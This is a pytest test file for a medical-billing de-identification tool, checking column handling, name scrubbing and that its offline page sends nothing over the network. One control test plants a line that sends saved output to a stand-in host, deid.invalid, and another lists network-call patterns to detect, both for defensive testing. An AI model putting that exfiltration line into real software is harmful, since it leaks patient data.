    name, data = footer_file()
    f = di.run(name, data, None, 3)
    text, rec, key = pick(f, '-deidentified.csv'), pick(f, '-deid-record.txt'), pick(f, '-visit-code-key.csv')
    out = table(text)
    assert len(out) == 1 + 8
    assert not re.search('QUELLWRIGHT|Tavisholt|Total|Printed|Page', text)
    assert 'Page' not in key and len(table(key)) == 1 + 8
    assert 'Rows: 8, under the header row. 0 rows above it left out (report titles). 5 rows under it left out ' \
           '(lines that fill fewer than half of the columns most lines fill, such as totals and printed-by lines, and ' \
           'lines with only one cell filled).' in rec


def short_file():
    lines = ['Enc#,CPT,Payer Name,Pay Amt,Remark']
    remarks = ['moved to 93101, acct 44172', 'paid $1,200.50 and $45.00', 'room 312, 5 units', 'appeal 2026']
    cpts = ['99214', '99214-25', 'G2211', '36415']
    for n in range(4):
        lines.append('%d,%s,SAMPLE PLAN A,40.00,"%s"' % (8100 + n, cpts[n], remarks[n]))
    return 'short.csv', ('\n'.join(lines) + '\n').encode(), cpts


def test_23_short_numbers_go_in_text_kept_by_hand_and_codes_stay():
    name, data, cpts = short_file()
    f = di.run(name, data, {'Remark': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    col = lambda h: {r[out[0].index(h)] for r in out[1:]}
    assert col('Remark') == {'moved to [number], acct [number]', 'paid $1,200.50 and $45.00', 'room 312, 5 units',
                             'appeal [number]'}
    assert col('CPT') == set(cpts)


def test_25_a_person_column_without_names_is_not_a_name_column():
    for head, vals in (('Emergency', ['Y', 'N']), ('Contact', ['805-555-0101', '']), ('MI', ['Q', 'J'])):
        lines = ['Enc#,%s,Notes' % head] + ['%d,%s,zorvia paid' % (8200 + n, vals[n % 2]) for n in range(4)]
        f = di.run('flag.csv', ('\n'.join(lines) + '\n').encode(), {'Notes': 'keep'}, 3)
        rec = pick(f, '-deid-record.txt')
        assert 'No patient name column was found to check it against.' in rec, head
        assert 'name word found in the file' not in rec, head


@pytest.mark.parametrize('second', ['Guarantor 2', 'Insured 2', 'Emergency Contact 1', 'Patient Nm', 'Patient Full'])
def test_26_numbered_and_short_name_headers_feed_the_name_check(second):
    lines = ['Enc#,Patient Name,%s,Notes' % second] + [
        '%d,"Pirrowyn, Ilsevy","QUELLWRIGHT, ZORVIA",zorvia paid' % (8300 + n) for n in range(3)]
    f = di.run('second.csv', ('\n'.join(lines) + '\n').encode(), {'Notes': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    assert {r[out[0].index('Notes')] for r in out[1:]} == {'[name] paid'}


@pytest.mark.parametrize('header', ['Patient Sex', 'Patient Gender', 'Patient Language', 'Last Activity', 'Emergency'])
def test_25_26_person_details_still_do_not_feed_the_name_check(header):
    lines = ['Enc#,%s,Notes' % header] + ['%d,Female,female zorvia paid' % (8400 + n) for n in range(3)]
    f = di.run('detail.csv', ('\n'.join(lines) + '\n').encode(), {'Notes': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    assert {r[out[0].index('Notes')] for r in out[1:]} == {'female zorvia paid'}
    assert 'name word found in the file' not in pick(f, '-deid-record.txt')


# ---------- 2 and 3. the page ----------
sync_api = pytest.importorskip('playwright.sync_api')


@pytest.fixture(scope='module')
def browser():
    with sync_api.sync_playwright() as p:
        try:
            b = p.chromium.launch()
        except Exception:                      # no bundled Chromium here: use one installed on this machine
            exe = os.environ.get('PW_CHROMIUM', '/opt/pw-browsers/chromium')
            b = p.chromium.launch(executable_path=exe) if Path(exe).exists() else p.chromium.launch(channel='chrome')
        yield b
        b.close()


def open_page(browser, url):
    ctx = browser.new_context(accept_downloads=True, service_workers='block')
    log = []
    ctx.on('request', lambda r: log.append(r.url))
    ctx.route(re.compile(r'^(https?|wss?|ftp)://'), lambda route: route.abort())
    ctx.on('page', lambda p: log.append('new window or tab: ' + p.url))
    page = ctx.new_page()
    log.clear()
    page.goto(url)
    return ctx, page, log


def outside(log, url):
    return [u for u in log if u != url and not u.startswith(('blob:', 'data:'))]


def use_page(page, folder, report=SAMPLE_XLSX):
    page.set_input_files('#report-file', str(report))
    page.wait_for_selector('#columns-wrap:not([hidden])', timeout=30000)
    page.select_option('select[data-col="Source"]', 'drop')
    page.locator('#record-text', has_text='- Source: dropped. Set by hand.').wait_for(state='attached', timeout=30000)
    saved = {}
    for kind in ('deidentified', 'record', 'key'):
        with page.expect_download() as d:
            page.click(f'[data-out="{kind}"]')
        d.value.save_as(folder / d.value.suggested_filename)
        saved[d.value.suggested_filename] = (folder / d.value.suggested_filename).read_text()
    page.wait_for_timeout(SETTLE_MS)
    return saved


def test_page_makes_no_network_requests(browser, tmp_path):
    url = PAGE.as_uri()
    ctx, page, log = open_page(browser, url)
    saved = use_page(page, tmp_path)
    windows = len(ctx.pages)
    ctx.close()
    bad = outside(log, url)
    print(f'\nRequests during a full run and {SETTLE_MS / 1000:g} s after the last save: {len(log)} (the page itself: '
          f'{log.count(url)}). Files saved: {len(saved)}. Network requests: {len(bad)}. Windows or tabs: {windows}')
    assert windows == 1 and bad == [], bad
    copy = table(pick(saved, '-deidentified.csv'))
    assert 'Source' not in copy[0] and 'Patient Name' not in copy[0] and len(copy) == 64
    assert '- Source: dropped. Set by hand.' in pick(saved, '-deid-record.txt')


def test_recorder_catches_a_late_request(browser, tmp_path):
    """Control: a copy of the page that sends data away half a second after a save. The policy doesn't govern
    navigating the tab, so the test has to catch it, and does."""
    html = PAGE.read_text().replace(
        'setTimeout(function () { URL.revokeObjectURL(url); }, 1000);',
        "setTimeout(function () { URL.revokeObjectURL(url); }, 1000); setTimeout(function () { location.href = ['ht', 'tps:', "
        "'//deid.invalid/?d='].join('') + encodeURIComponent(outputs[name].slice(0, 200)); }, 500);", 1)
    assert 'deid.invalid' in html
    copy = tmp_path / 'late.html'
    copy.write_text(html)
    ctx, page, log = open_page(browser, copy.as_uri())
    try:
        use_page(page, tmp_path)
    except Exception as e:                     # the planted navigation can tear the page down mid-save
        print('page torn down mid-run:', repr(e)[:300])
        page.wait_for_timeout(1000)
    ctx.close()
    assert any('deid.invalid' in u for u in outside(log, copy.as_uri())), log


def test_policy_blocks_connections(browser):
    url = PAGE.as_uri()
    ctx, page, log = open_page(browser, url)
    outcome = page.evaluate("fetch('https://deid.invalid/x').then(() => 'sent', e => 'refused: ' + e.name)")
    ctx.close()
    assert outcome.startswith('refused') and outside(log, url) == []


def test_source_has_no_network_code():
    src = PAGE.read_text()
    for pat in (r'https?://', r'\bfetch\s*\(', r'XMLHttpRequest', r'WebSocket', r'EventSource', r'sendBeacon', r'importScripts',
                r'<script[^>]+src=', r'<link\b', r'@import', r'(?<![\w.])url\(', r'<iframe', r'<form\b', r'navigator\.serviceWorker',
                r'<a\b', r'window\.open', r'location\.'):
        assert not re.search(pat, src, re.I), pat
    assert "connect-src 'none'" in src and "default-src 'none'" in src


def second_file():
    """Made-up rows: a patient name column, every kind of second person column, flag columns and notes. Sample data."""
    lines = ['Enc#,Patient Name,Guarantor 2,Insured 2,Emergency Contact 1,Patient Nm,Emergency,Contact,MI,Patient Sex,Notes']
    for n in range(4):
        lines.append('%d,"Pirrowyn, Ilsevy","QUELLWRIGHT, ZORVIA",Tavisholt,"Brennavar, Quenna",Oskendale,%s,805-555-0101,Q,'
                     'Female,"zorvia, ambrel, quenna and tobrin paid. Female, Y"' % (8500 + n, 'YN'[n % 2]))
    return 'second.csv', ('\n'.join(lines) + '\n').encode()


def denial_file():
    """Made-up denial report rows in the shape of a practice management export: reason codes beside remark text, and a
    yes or no column. Sample data."""
    lines = ['Enc#,DOS,Payer Name,CPT,Billed Amt,Rsn Cds/Remarks,Rsn Cds/Remarks Desc,Still open?,Tran Cd']
    codes = ['CO-16 N290', 'PR1, MA130', 'co-97 per Zorvia Quellwright 805-555-0101', 'CO 45/N479', '', 'OA23 (see note)',
             'CO-16 DOB 3 14 62', 'CO-45 pt is 94 yo', 'CO-45 pt 94F', 'CO-45 F94 pt', 'CO-16*', 'CO- 16']
    flags = ['Yes', 'No', 'yes', 'N', '', 'NO', 'y', 'n', 'Y', 'N', 'Yes', 'No']
    for n in range(len(codes)):
        lines.append('%d,03/%02d/2026,SAMPLE PLAN A,99214,165.00,"%s",Claim lacks information,%s,X%d'
                     % (8700 + n, n + 1, codes[n], flags[n], n))
    return 'denial report.csv', ('\n'.join(lines) + '\n').encode()


def test_reason_codes_stay_as_codes_only_and_a_yes_no_column_stays():
    name, data = denial_file()
    f = di.run(name, data, None, 5)
    out, rec = table(pick(f, '-deidentified.csv')), pick(f, '-deid-record.txt')
    head = out[0]
    assert 'Rsn Cds/Remarks' in head and 'Still open?' in head
    assert 'Rsn Cds/Remarks Desc' not in head and 'Tran Cd' not in head
    col = lambda h: [r[head.index(h)] for r in out[1:]]
    # a bare number beside typed words could be a birth date or an age, so it goes with the words
    assert sorted(col('Rsn Cds/Remarks')) == sorted(['CO-16 N290', 'PR1 MA130', 'CO-97', 'CO 45 N479', '', 'OA23',
                                                     'CO-16', 'CO-45', 'CO-45', 'CO-45', 'CO-16', 'CO 16'])
    assert sorted(col('Still open?')) == sorted(['Yes', 'No', 'yes', 'N', '', 'NO', 'y', 'n', 'Y', 'N', 'Yes', 'No'])
    text = pick(f, '-deidentified.csv')
    assert 'Zorvia' not in text and 'Quellwright' not in text and '805' not in text and 'note' not in text
    assert not any(re.search(r'\b(3|14|62|94)', v) for v in col('Rsn Cds/Remarks'))     # 94F is an age, not a code
    assert '- Rsn Cds/Remarks: kept (reason or remark codes, other words removed).' in rec
    assert '- Still open?: kept (a yes or no flag).' in rec
    assert 'non-code words in a code column' in rec


def test_a_code_column_kept_by_hand_still_holds_codes_only():
    name, data = denial_file()
    f = di.run(name, data, {'Rsn Cds/Remarks': 'keep'}, 5)
    out, rec = table(pick(f, '-deidentified.csv')), pick(f, '-deid-record.txt')
    col = [r[out[0].index('Rsn Cds/Remarks')] for r in out[1:]]
    assert 'CO-97' in col and not any(re.search(r'Zorvia|Quellwright|805|94', v) for v in col)
    assert '- Rsn Cds/Remarks: kept (set by hand, reason or remark codes, other words removed).' in rec


def test_a_column_with_anything_but_yes_or_no_still_drops():
    data = b'Enc#,Pay Amt,Still open?\n' + b''.join(b'%d,10.00,%s\n' % (100 + n, v) for n, v in
                                                     enumerate([b'Yes', b'No', b'Yes per Zorvia']))
    out = table(pick(di.run('x.csv', data, None, 5), '-deidentified.csv'))
    assert 'Still open?' not in out[0]


def status_file(cells=None):
    """Made-up rows with a status column like a billing company's denial report (Open Balance, Not in Ins Aging) and a
    second status column with mixed case, slashes and a dash. Sample data."""
    cells = cells or ['Open Balance', 'Not in Ins Aging', 'open balance', '', 'NOT IN INS AGING', 'Open Balance']
    lines = ['Enc#,DOS,Payer Name,CPT,Billed Amt,Still open?,Worked?']
    for n, c in enumerate(cells):
        lines.append('%d,03/%02d/2026,SAMPLE PLAN A,99214,165.00,"%s",%s' % (8800 + n, n + 1, c, ['Paid/Closed', 'Pending', 'Denied - appealed'][n % 3]))
    return 'status report.csv', ('\n'.join(lines) + '\n').encode()


def test_a_status_word_column_stays_and_says_so():
    name, data = status_file()
    f = di.run(name, data, None, 5)
    out, rec = table(pick(f, '-deidentified.csv')), pick(f, '-deid-record.txt')
    col = lambda h: sorted(r[out[0].index(h)] for r in out[1:])
    assert col('Still open?') == sorted(['Open Balance', 'Not in Ins Aging', 'open balance', '', 'NOT IN INS AGING', 'Open Balance'])
    assert col('Worked?') == sorted(['Paid/Closed', 'Pending', 'Denied - appealed'] * 2)
    assert '- Still open?: kept (status words only, such as Open Balance).' in rec
    assert '- Worked?: kept (status words only, such as Open Balance).' in rec


def test_an_odd_space_in_a_status_cell_reads_as_a_space():
    name, data = status_file(['Open Balance', 'Pending\u00a0Review', 'Not in Ins Aging', 'Open Balance'])
    out = table(pick(di.run(name, data, None, 5), '-deidentified.csv'))
    assert 'Pending Review' in {r[out[0].index('Still open?')] for r in out[1:]}


@pytest.mark.parametrize('cell', ['Open Balance Quorvel', 'Quorvel Priya', 'Paid 3/14', 'Open Balance 805',
                                  'Not in Ins Aging per Zorvia', 'open open open open open open open', 'Open, Balance',
                                  'Pat', 'Open Balance (JJ)', 'Pending\u00a0Quorvel', 'Bal', 'N Bal', 'In Bal', 'N Y',
                                  'Hold', 'Due Past', 'In', 'On', 'Past Due Quorvel', 'Balance', 'Void', 'Zero', 'Write',
                                  'Process', 'Patient', 'In Balance', 'No Zero', 'Zero Write', 'No', 'Yes', 'True', 'N',
                                  'Balance Quorvel', 'Zero Balance Quorvel', 'N/A Priya', 'On Hold..'])
def test_a_status_column_with_any_other_word_drops(cell):
    name, data = status_file(['Open Balance', 'Not in Ins Aging', cell, 'Open Balance'])
    f = di.run(name, data, None, 5)
    out, rec = table(pick(f, '-deidentified.csv')), pick(f, '-deid-record.txt')
    assert 'Still open?' not in out[0]
    assert '- Still open?: dropped (not recognized).' in rec
    assert not re.search(r'Quorvel|Priya|Zorvia|805|3/14|JJ', pick(f, '-deidentified.csv'))


@pytest.mark.parametrize('cell', ['N/A', 'n/a', 'Write-off', 'In Process', 'Zero Balance', 'Partially Paid', 'Paid.',
                                  'On Hold', 'on  hold', 'Past Due', 'Completed', 'Appeal', 'In Review', 'Not Paid',
                                  'On Hold.', 'Past Due.', 'N/A.', 'N / A', 'Write Off', 'write - off', 'Written Off',
                                  'Under Review', 'Rebilled', 'Patient Balance', 'In Collections', 'Balance Due',
                                  'No Balance', 'Past Due Balance', 'Voided', 'Processed'])
def test_realistic_status_cells_keep_the_column(cell):
    name, data = status_file(['Open Balance', 'Not in Ins Aging', cell, 'Open Balance'])
    out = table(pick(di.run(name, data, None, 5), '-deidentified.csv'))
    assert 'Still open?' in out[0]
    assert cell in [r[out[0].index('Still open?')] for r in out[1:]]


@pytest.mark.parametrize('surname', ['Bal', 'Balance', 'Void', 'Zero', 'Write', 'Process', 'Patient', 'Due', 'True'])
def test_a_surname_alone_in_an_unknown_column_is_not_a_status(surname):
    """A surname that is also a status or joining word, beside a name column: the unknown column still drops."""
    lines = ['Enc#,Patient Name,DOS,CPT,Pay Amt,Client']
    for n, v in enumerate([surname, surname, 'In ' + surname, 'No ' + surname]):
        lines.append('%d,"%s, Zorvia",03/%02d/2026,99214,10.00,%s' % (9100 + n, surname, n + 1, v))
    f = di.run('statement.csv', ('\n'.join(lines) + '\n').encode(), None, 5)
    out, rec = table(pick(f, '-deidentified.csv')), pick(f, '-deid-record.txt')
    assert 'Client' not in out[0] and '- Client: dropped (not recognized).' in rec
    assert not re.search(r'(?i)\b%s\b|Zorvia' % surname, pick(f, '-deidentified.csv'))


@pytest.mark.parametrize('cells', [['No', 'Open Balance', 'No'], ['True', 'Open Balance'], ['Y', 'N', 'Paid'],
                                   ['Yes', 'Not in Ins Aging'], ['FALSE', 'Paid']])
def test_a_yes_or_no_beside_status_words_drops_the_column(cells):
    name, data = status_file(cells)
    f = di.run(name, data, None, 5)
    assert 'Still open?' not in table(pick(f, '-deidentified.csv'))[0]
    assert '- Still open?: dropped (not recognized).' in pick(f, '-deid-record.txt')


def test_a_plain_yes_or_no_column_is_still_a_flag():
    name, data = status_file(['Yes', 'No', 'Open', 'closed', 'Y'])
    f = di.run(name, data, None, 5)
    assert 'Still open?' in table(pick(f, '-deidentified.csv'))[0]
    assert '- Still open?: kept (a yes or no flag).' in pick(f, '-deid-record.txt')

NEW_CASES = {'denial': (denial_file, {}), 'denial-keep': (denial_file, {'Tran Cd': 'keep'}),
             'denial-hand': (denial_file, {'Rsn Cds/Remarks': 'keep'}), 'status': (status_file, {}),
             'status-name': (lambda: status_file(['Open Balance', 'Quorvel Priya']), {}),
             'status-phrases': (lambda: status_file(['N/A', 'On Hold', 'Write-off', 'Paid.', 'In Bal']), {}),
             'status-real': (lambda: status_file(['N/A', 'On  Hold', 'Write-off', 'Paid.', 'Past Due', 'Zero Balance']), {}),
             'status-mixed': (lambda: status_file(['N / A', 'Write - Off.', 'No', 'Balance Due', 'Zero']), {}),
             'status-phrase-only': (lambda: status_file(['n / a.', 'Write - Off.', 'Balance Due', 'past due balance']), {}),'selfpay': (selfpay_file, {}), 'typed3': (lambda: typed_file(3), {}), 'typed30': (lambda: typed_file(30), {}),
             'letters': (letters_file, {'Notes': 'keep'}), 'footer': (footer_file, {}),
             'short': (lambda: short_file()[:2], {'Remark': 'keep', 'Payer Name': 'keep'}),
             'second': (second_file, {'Notes': 'keep', 'Emergency': 'keep'}),
             'sheet': (lambda: ('Zorvia statement.xlsx', _xlsx_with_sheet('QUELLWRIGHT Z')), {'Notes': 'keep'}),
             'flags': (lambda: mostly_flags_file(), {'Notes': 'keep'}), 'funded': (lambda: funded_file()[:2], {}),
             'printed': (lambda: printed_file(), {'Claim Status': 'keep'}), 'grouped': (lambda: grouped_file(), {}),
             'across': (lambda: across_file(), {'Notes': 'keep'}), 'across-default': (lambda: across_file(), {}),
             'traps': (lambda: traps_file(), {'Remark': 'keep'}),
             'split': (lambda: split_file(), {}), 'rr1': (lambda: rr1_file(), {'Remark': 'keep'}),
             'joins': (lambda: joins_file(), {}),
             'joining-cells': (lambda: joining_cells_file(), {}),
             'fallback': (lambda: fallback_file(), {}),
             'filename': (lambda: ('QUELLWRIGHT ZORVIA cpt payment report.csv', SAMPLE_CSV.read_bytes()), {'Remark': 'keep'})}


@pytest.mark.parametrize('case', ['csv', 'xlsx', 'edge', 'edge-override', 'review', 'nextgen', 'leak', 'leak-keep', 'accent', 'noname']
                         + list(NEW_CASES))
def test_page_matches_script(browser, case):
    if case in NEW_CASES:
        (name, data), ov = NEW_CASES[case][0](), NEW_CASES[case][1]
    elif case == 'csv':
        name, data, ov = SAMPLE_CSV.name, SAMPLE_CSV.read_bytes(), {}
    elif case == 'xlsx':
        name, data, ov = SAMPLE_XLSX.name, SAMPLE_XLSX.read_bytes(), {}
    elif case == 'review':
        (name, data), ov = review_file(), {'Weird': 'year', 'Remark': 'keep'}
    elif case == 'nextgen':
        (name, data), ov = nextgen_file(), {'Tran Dt': 'year'}
    elif case == 'noname':
        (name, data), ov = noname_file(), NONAME_KEEP
    elif case == 'accent':
        (name, data), ov = accent_file(), ACCENT_KEEP
    elif case.startswith('leak'):
        (name, data), ov = name_leak_file(), ({h: 'keep' for h in FREE_TEXT_HEADERS} if case == 'leak-keep' else {})
    else:
        (name, data), ov = edge_file(), ({'Item Detail': 'keep', 'Payer': 'code'} if case == 'edge-override' else {})
    py = di.run(name, data, ov, 42)
    url = PAGE.as_uri()
    ctx, page, log = open_page(browser, url)
    js = page.evaluate("""async ([name, b64, ov]) => {
        const u8 = Uint8Array.from(atob(b64), c => c.charCodeAt(0));
        return (await window.deidentify.run(name, u8, ov, 42)).files; }""", [name, base64.b64encode(data).decode(), ov])
    ctx.close()
    assert list(js) == list(py)
    for k in py:
        assert js[k] == py[k], f'{case}: {k} differs between the page and the script'
    if case.startswith('leak'):
        assert not NAME_WORDS.search(''.join(js.values())), f'{case}: a patient name survived on the page'
    if case == 'accent':
        assert not ACCENT_WORDS.search(''.join(js.values())), 'an accented name survived on the page'


def test_page_reports_a_damaged_excel_file(browser, tmp_path):
    bad = tmp_path / 'cut-off.xlsx'
    bad.write_bytes(SAMPLE_XLSX.read_bytes()[:400])
    ctx, page, log = open_page(browser, PAGE.as_uri())
    page.set_input_files('#report-file', str(bad))
    page.locator('#summary.err').wait_for(timeout=10000)
    msg = page.text_content('#summary')
    ctx.close()
    assert msg.startswith('Stopped:') and 'Excel' in msg


def test_page_codes_hold_across_a_column_change(browser, tmp_path):
    """Save the copy, change a column, save the key: the key still matches the copy saved first."""
    ctx, page, log = open_page(browser, PAGE.as_uri())
    page.set_input_files('#report-file', str(SAMPLE_CSV))
    page.wait_for_selector('#columns-wrap:not([hidden])')
    with page.expect_download() as d:
        page.click('[data-out="deidentified"]')
    copy = table(Path(d.value.path()).read_text())
    page.select_option('select[data-col="Notes"]', 'keep')
    page.locator('#summary', has_text='save all three files again').wait_for(timeout=10000)
    with page.expect_download() as d:
        page.click('[data-out="key"]')
    key = {r[2]: r[1] for r in table(Path(d.value.path()).read_text())[1:] if r[0] == 'Enc#'}
    ctx.close()
    orig = table(SAMPLE_CSV.read_text())
    dos = {r[0]: r[3][6:] for r in orig[4:]}
    assert all(dos[key[r[0]]] == r[2] for r in copy[1:])


def test_cli_writes_three_files(tmp_path):
    r = subprocess.run([sys.executable, str(ROOT / 'deidentify.py'), str(SAMPLE_XLSX), '--out', str(tmp_path), '--keep', 'Notes'],
                       check=True, capture_output=True, text=True)
    assert sorted(p.name for p in tmp_path.iterdir()) == ['cpt-payment-report-deid-record.txt',
                                                          'cpt-payment-report-deidentified.csv',
                                                          'cpt-payment-report-visit-code-key.csv']
    assert 'Share only the -deidentified.csv' in r.stdout


# ---------- round 1 review of the branch. Every name and row is made up. ----------
def mostly_flags_file(header='Guarantor'):
    lines = ['Enc#,Patient Name,%s,Payer Name,Paid Amt,Notes' % header]
    for n in range(10):
        named = n % 3 == 0
        lines.append('%d,"Pirrowyn, Ilsevy",%s,SAMPLE PLAN A,10.00,%s' % (
            8600 + n, 'ZORVIA QUELLWRIGHT' if named else ('Mother' if 'Contact' in header else 'SELF'),
            'zorvia quellwright paid' if named else 'paid'))
    return 'flags.csv', ('\n'.join(lines) + '\n').encode()


@pytest.mark.parametrize('header', ['Guarantor', 'Emergency Contact'])
def test_r1_a_name_column_that_is_mostly_flags_still_feeds_the_check(header):
    name, data = mostly_flags_file(header)
    f = di.run(name, data, {'Notes': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    assert {r[out[0].index('Notes')] for r in out[1:]} == {'[name] [name] paid', 'paid'}
    assert 'Every name word found in the file\'s name columns became [name]' in pick(f, '-deid-record.txt')


def test_r1_a_name_header_with_a_free_text_word_still_feeds_the_check():
    lines = ['Enc#,Patient Name Info,Notes'] + ['%d,"QUELLWRIGHT, ZORVIA",zorvia paid' % (8700 + n) for n in range(3)]
    f = di.run('info.csv', ('\n'.join(lines) + '\n').encode(), {'Notes': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    assert {r[out[0].index('Notes')] for r in out[1:]} == {'[name] paid'}


def funded_file():
    lines = ['Enc#,Payer Name,DOS,CPT,Pay Amt,Fin Class']
    payers = ['SAMPLE SELF FUNDED PLAN', 'Sample Self-Insured Schools Trust', 'SAMPLE EMPLOYERS SELF INSURED',
              'Sample Cash Balance Health']
    for n in range(40):
        lines.append('%d,%s,01/%02d/2026,99213,40.00,%s' % (8800 + n, payers[n % 4], n % 27 + 1,
                                                          ['Self Insured', 'Self Funded'][n % 2]))
    return 'funded.csv', ('\n'.join(lines) + '\n').encode(), payers


def test_r1_self_funded_and_self_insured_payers_stay():
    name, data, payers = funded_file()
    out = table(pick(di.run(name, data, None, 3), '-deidentified.csv'))
    assert {r[out[0].index('Payer Name')] for r in out[1:]} == set(payers)
    assert {r[out[0].index('Fin Class')] for r in out[1:]} == {'Self Insured', 'Self Funded'}


def printed_file():
    """Full data rows whose status or note starts like a footer word. Sample data."""
    lines = ['Enc#,Payer Name,DOS,CPT,Billed Amt,Pay Amt,Claim Status,Sv It Desc']
    status = ['Printed', 'Paid', 'Total', 'Page 2']
    desc = ['SUBTOTAL COLECTOMY', 'PRINTED RECORDS FEE', 'Printed statement and mailed', 'OFFICE VISIT']
    for n in range(40):
        lines.append('%d,SAMPLE PLAN A,01/%02d/2026,99213,40.00,30.00,%s,%s' % (8900 + n, n % 27 + 1, status[n % 4], desc[n % 4]))
    return 'printed.csv', ('\n'.join(lines) + '\n').encode()


def test_r1_data_rows_that_start_like_a_footer_stay():
    name, data = printed_file()
    f = di.run(name, data, None, 3)
    assert len(table(pick(f, '-deidentified.csv'))) == 1 + 40
    assert 'under it left out' not in pick(f, '-deid-record.txt')


@pytest.mark.parametrize('footer', [',Prepared for TAVISHOLT AMBREL,,,6750.00,,,,3903.00,,,,,',
                                    ',TOTAL PAYMENTS TAVISHOLT AMBREL,,,6750.00,,,,3903.00,,,,,',
                                    ',Payer Total SAMPLE PLAN A TAVISHOLT,,,6750.00,,,,,,,,,',
                                    ',Report generated by SAMPLE USER for TAVISHOLT AMBREL,,,,,,,,,,,,x'])
def test_r1_a_footer_with_other_wording_is_left_out(footer):
    name, data = nextgen_file()
    data = data.replace(b'\r\n\r\n', ('\r\n' + footer + '\r\n').encode(), 1)
    f = di.run(name, data, None, 7)
    text = pick(f, '-deidentified.csv')
    assert len(table(text)) == 1 + 40 and 'TAVISHOLT' not in text


def test_r1_short_numbers_after_a_dot_or_in_a_pair_go():
    lines = ['Enc#,Remark', '9000,"acct.44172, zips 93101,93102, $45000 and 45000.00, 0.12345"']
    f = di.run('pair.csv', ('\n'.join(lines) + '\n').encode(), {'Remark': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    assert out[1][1] == 'acct.[number], zips [number],[number], $45000 and 45000.00, 0.12345'


@pytest.mark.parametrize('n_rows', [3, 6])
def test_r1_long_payer_names_stay_in_a_short_file(n_rows):
    payers = ['Sample Health Plan of the Central Valley', 'Sample Workers Compensation Insurance Fund',
              'Sample Medicare Advantage Prescription Plan', 'Sample Dental and Vision Benefit Trust',
              'Sample Employers Health Coalition Plan', 'Sample Behavioral Health Partners Network']
    lines = ['Enc#,Payer Name,Fin Class,Pay Amt'] + ['%d,%s,Commercial plan,10.00' % (9100 + n, payers[n]) for n in range(n_rows)]
    out = table(pick(di.run('long.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert out[0] == ['Enc#', 'Payer Name', 'Fin Class', 'Pay Amt']


# ---------- round 2 review of the branch. Every name and row is made up. ----------
NG = 'Enc#,Payer Name,DOS,CPT,Billed Amt,Aprv Amt,Alwd Amt,Tran Dt,Pay Amt,Source,Sv It Desc,Unit Price,Fin Class,Enc Referring'


def grouped_file():
    """A grouped report: the visit number and dates print once per visit and are blank on the lines under it."""
    lines = [NG]
    for n in range(30):
        top = n % 3 == 0
        lines.append('%s,SAMPLE PLAN A,%s,99213,225.00,130.10,130.10,%s,130.10,ERA,OFFICE VISIT,225.00,Commercial,SAMPLE PROVIDER ONE MD'
                     % (5500 + n if top else '', '01/%02d/2026' % (n + 1) if top else '', '02/%02d/2026' % (n % 27 + 1) if top else ''))
    return 'grouped.csv', ('\n'.join(lines) + '\n').encode()


def test_r2_grouped_report_keeps_every_line():
    name, data = grouped_file()
    f = di.run(name, data, None, 3)
    assert len(table(pick(f, '-deidentified.csv'))) == 1 + 30
    assert 'under it left out' not in pick(f, '-deid-record.txt')


@pytest.mark.parametrize('head,row,blank_every', [
    ('Payer Name,Payer ID,CPT,Units,Billed Amt,Paid Amt', 'SAMPLE PLAN A,%s,99213,1,40.00,30.00', 4),
    ('Payer Name,CPT,Paid Amt,Check #', 'SAMPLE PLAN A,99213,30.00,%s', 2)])
def test_r2_a_summary_with_a_sometimes_blank_number_keeps_every_line(head, row, blank_every):
    lines = [head] + [row % ('' if n % blank_every == 0 else str(70000 + n)) for n in range(40)]
    f = di.run('summary.csv', ('\n'.join(lines) + '\n').encode(), None, 3)
    assert len(table(pick(f, '-deidentified.csv'))) == 1 + 40


@pytest.mark.parametrize('footer', [',Printed by SAMPLE USER for TAVISHOLT AMBREL,12/02/2026,,,',
                                    'Totals:,TAVISHOLT AMBREL,,,6750.00,', 'Printed:,SAMPLE USER TAVISHOLT,'])
def test_r2_a_footer_with_a_date_or_a_label_in_the_visit_column_is_left_out(footer):
    name, data = nextgen_file()
    data = data.replace(b'\r\n\r\n', ('\r\n' + footer + '\r\n').encode(), 1)
    text = pick(di.run(name, data, None, 7), '-deidentified.csv')
    assert len(table(text)) == 1 + 40 and 'TAVISHOLT' not in text


@pytest.mark.parametrize('head,cell', [('Patient Name', '"Son, Minh"'), ('Patient Name', '"SELF, ZORVIA"'),
                                       ('Patient Name', '"No, Ambrel"'), ('Last Name,First Name', 'Son,Minh')])
def test_r2_a_patient_named_like_a_flag_word_is_still_hidden(head, cell):
    lines = ['Enc#,%s,Payer Name,Paid Amt,Notes' % head] + ['%d,%s,SAMPLE PLAN A,10.00,son self no called to pay' % (9600 + n, cell)
                                                             for n in range(3)]
    f = di.run('flagname.csv', ('\n'.join(lines) + '\n').encode(), {'Notes': 'keep'}, 3)
    out = table(pick(f, '-deidentified.csv'))
    got = {r[out[0].index('Notes')] for r in out[1:]}
    word = cell.strip('"').split(',')[0].lower()
    assert len(got) == 1 and word not in got.pop().split()
    assert 'Every name word found in the file\'s name columns became [name]' in pick(f, '-deid-record.txt')


def test_r2_self_administered_plans_stay():
    lines = ['Enc#,Payer Name,DOS,Pay Amt'] + ['%d,%s,01/%02d/2026,10.00' % (9700 + n, ['Sample Self Administered Trust',
                                               'SAMPLE SELF-ADMINISTERED PLAN'][n % 2], n + 1) for n in range(6)]
    out = table(pick(di.run('admin.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv'))
    assert {r[1] for r in out[1:]} == {'Sample Self Administered Trust', 'SAMPLE SELF-ADMINISTERED PLAN'}


def test_r2_a_footer_filling_half_of_a_narrow_file_is_left_out():
    lines = ['Enc#,Payer Name,Pay Amt,Fin Class'] + ['%d,SAMPLE PLAN A,30.00,Commercial' % (9800 + n) for n in range(12)]
    lines.append(',Prepared for TAVISHOLT AMBREL,300.00,')
    text = pick(di.run('narrow.csv', ('\n'.join(lines) + '\n').encode(), None, 3), '-deidentified.csv')
    assert len(table(text)) == 1 + 12 and 'TAVISHOLT' not in text


# ---------- names across the file, labeled names and the planted-trap set. Every name and row is made up. ----------
def pick(files, suffix):
    return next(v for k, v in files.items() if k.endswith(suffix))


def across_file():
    """Made-up rows: a note on one row names the patient from another row, a payer cell and a provider cell carry
    another row's full name, and labeled names sit in kept text. Sample data."""
